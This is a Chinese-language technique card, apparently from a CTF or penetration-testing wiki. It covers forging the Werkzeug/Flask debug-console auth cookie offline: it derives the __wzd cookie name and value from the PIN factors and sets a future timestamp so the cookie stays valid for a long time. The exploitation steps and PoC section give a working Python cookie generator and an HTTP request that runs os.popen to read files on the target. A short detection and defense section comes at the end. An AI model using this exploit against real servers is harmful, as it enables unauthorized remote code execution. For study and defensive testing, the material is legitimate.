---
id: web-python-framework-werkzeug-debug-auth-cookie-offline-forge
title: Werkzeug 调试控制台认证 cookie 离线伪造：__wzd<SHA1 前 20 位> + 未来时间戳|hash_pin(pin)
type: scenario
domain: web
path: web/python/framework
technique: werkzeug-debug-auth-cookie-offline-forge
tags:
- werkzeug
- flask
- debug
- cookie-forgery
- sha1
- pin
- console
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1138
  verified_at: '2026-12-13T09:04:11+08:00'
  notes: 已对照原文全文与27张图片核对；check_pin_trust条件按源码改为time.time减PIN_TIME小于ts正确并纠正原文错误说法；未来时间戳伪造cookie与图17图27实测一致
url: /docs/web/python/framework/web-python-framework-werkzeug-debug-auth-cookie-offline-forge/
draft: false
kb_aliases:
- __wzd cookie 伪造
- hash_pin pin added salt
- check_pin_trust
- Werkzeug debug cookie 手算
- pin_auth cookie
- flood 时间戳绕过
---

## 一句话结论

Werkzeug 调试器的认证 cookie 不是服务端随机会话，而是可离线计算的：cookie 名为 `__wzd` + `sha1(六要素 bits + "cookiesalt")[:20]`，值为 `时间戳|sha1("<pin> added salt")[:12]`；`check_pin_trust` 只要求时间戳满足 `time.time() - PIN_TIME < ts`（一周内有效），因此填入一个未来时间戳即可长期有效。拿到 PIN 六要素后无需调用 `pinauth`、也无需回读 `Set-Cookie`，直接伪造该 cookie 就能执行调试控制台命令。

## 原理

- **cookie 名可计算**：`get_pin_and_cookie_name()` 用 SHA1 依次吃入 `probably_public_bits`（用户名、modname、app 名、moddir）与 `private_bits`（`str(uuid.getnode())`、`get_machine_id()`），再 `h.update(b"cookiesalt")`，取 `h.hexdigest()[:20]` 拼成 `__wzd<20位>`；与 PIN 计算共用同一个哈希前缀。
- **cookie 值可计算**：`pin_auth` 认证成功时写入 `f"{int(time.time())}|{hash_pin(pin)}"`，其中 `hash_pin(pin) = sha1(f"{pin} added salt".encode()).hexdigest()[:12]`。
- **服务端校验逻辑**（`check_pin_trust`）：取 cookie 值按 `|` 分割；`ts` 必须全是数字；`pin_hash == hash_pin(self.pin)`；最后 `return (time.time() - PIN_TIME) < int(ts)`，`PIN_TIME = 60*60*24*7`。即时间戳只要不早于“当前时间减一周”就算有效——用 `int(time.time()*2 + PIN_TIME)` 这样的未来值必然通过，cookie 也就长期有效。
- **为什么这很重要**：常规路径是 `GET /console?__debugger__=yes&cmd=pinauth&pin=<pin>&s=<SECRET>` 让服务端下发 `Set-Cookie`；在盲打（无法读取响应头）、SSRF 转发、或只能构造单次带 Cookie 请求的场景下拿不到 Set-Cookie，就必须自己算 cookie。
- **执行命令还需两个参数**：`s` 为调试页源码中的 `SECRET`（访问 `/console` 页面源码或触发异常页获取），`frm` 为异常页各帧的 `id="frame-<数字>"`（无异常或取第一帧时为 0）；请求形如 `?__debugger__=yes&cmd=<python>&frm=0&s=<SECRET>`，并带伪造的 `__wzd` cookie。
- `get_machine_id()` 取值：先读 `/etc/machine-id`，没有则读 `/proc/sys/kernel/random/boot_id`，再取 `/proc/self/cgroup` 第一行最后一个 `/` 之后的部分拼接（容器场景 cgroup 路径可能是 `0::/`，此时为空不加）。

## 触发条件

- Flask 以 debug 模式运行，Werkzeug 调试控制台可达（>=3.0.3 需配合 Host 头绕过）。
- 已能收集 PIN 六要素（用户名、modname、app 名、moddir、MAC 十进制、machine_id），从而同时得到 PIN 与 cookie 名。
- 能发送携带自定义 Cookie 与查询参数的 HTTP 请求；能得到 `SECRET`（页面源码/异常页）。
- 目标版本 cookie 格式与 `hash_pin`/`check_pin_trust` 逻辑一致（Werkzeug 2.x/3.x）。

## 利用步骤

1. 收集六要素并计算 PIN 与 `cookie_name`（同一份 SHA1 前缀）。
2. 计算 cookie 值：取未来时间戳（如 `int(time.time()*2 + 60*60*24*7)`）与 `hash_pin(pin)` 拼接。
3. 获取 `s`（`/console` 页面源码中的 `SECRET = "..."`）与 `frm`（异常页帧 id，默认 0）。
4. 发送 `GET /console?__debugger__=yes&cmd=<payload>&frm=0&s=<SECRET>`，Cookie 带 `__wzd...=<ts>|<hash>`。
5. 响应中出现命令输出即成功；可用 `print(...)`、`__import__('os').popen(...).read()` 等读文件或执行命令。

## PoC

```python
import hashlib, time

def hash_pin(pin: str) -> str:
    return hashlib.sha1(f"{pin} added salt".encode("utf-8", "replace")).hexdigest()[:12]

cookie_name = "__wzd215e2ddd208f26855a0e"   # 由六要素 SHA1 得到
pin = "510-466-626"
cookie_value = f"{int(time.time() * 2 + 60 * 60 * 24 * 7)}|{hash_pin(pin)}"
print(cookie_name, cookie_value)
```

```http
GET /console?__debugger__=yes&cmd=__import__('os').popen('cat /flag').read()&frm=0&s=<SECRET> HTTP/1.1
Host: 127.0.0.1
Cookie: __wzd215e2ddd208f26855a0e=<未来时间戳>|<hash_pin>
Connection: close
```

服务端校验：`pin_hash == hash_pin(self.pin)` 且 `time.time()-PIN_TIME < ts`，两条件都满足即执行 `cmd`。

## 变体与关联

- 正常路径：调用 `pinauth` 拿 `Set-Cookie`（见 [[web-python-framework-flask-werkzeug-debug-pin-forgery]]），本卡用于拿不到响应头的盲场景。
- 版本差异：Werkzeug 1.0.x 用 MD5 生成 PIN/cookie 名；2.x 起用 SHA1。cookie 值与 `hash_pin` 的固定盐 `" added salt"` 以目标版本源码为准。
- 新版本远程访问：Werkzeug >=3.0.3 需先把 Host 改为回环地址，见 [[web-python-framework-werkzeug-debug-trusted-hosts-host-bypass]]。
- 时间戳技巧：未来值只是省去计算“当前时间”的误差；任何 `ts > now - 一周` 的值都有效，并非必须大于 `now + 一周`。
- 边界：若目标设置了自定义 PIN（`WERKZEUG_DEBUG_PIN`）且无法获得，本链只能到 cookie 名；若调试器仅回环监听且无法建连，则不可达。

## 检测与防御

- 检测：`/console` 请求携带 `__debugger__=yes`、`frm=`、`s=` 与 `__wzd` 开头的 Cookie；cookie 值的时间戳明显超前于当前时间；异常页/调试页被访问后紧跟带 cookie 的命令请求。
- 防御：生产环境禁用 debug；调试器只绑定 127.0.0.1；设置随机 `WERKZEUG_DEBUG_PIN` 并限制来源；升级 Werkzeug 并保持 trusted_hosts 默认。
- 加固：不要依赖“PIN 只在服务端/浏览器链路中”的假设——cookie 与 PIN 同源可算，泄露六要素等于控制台失守。
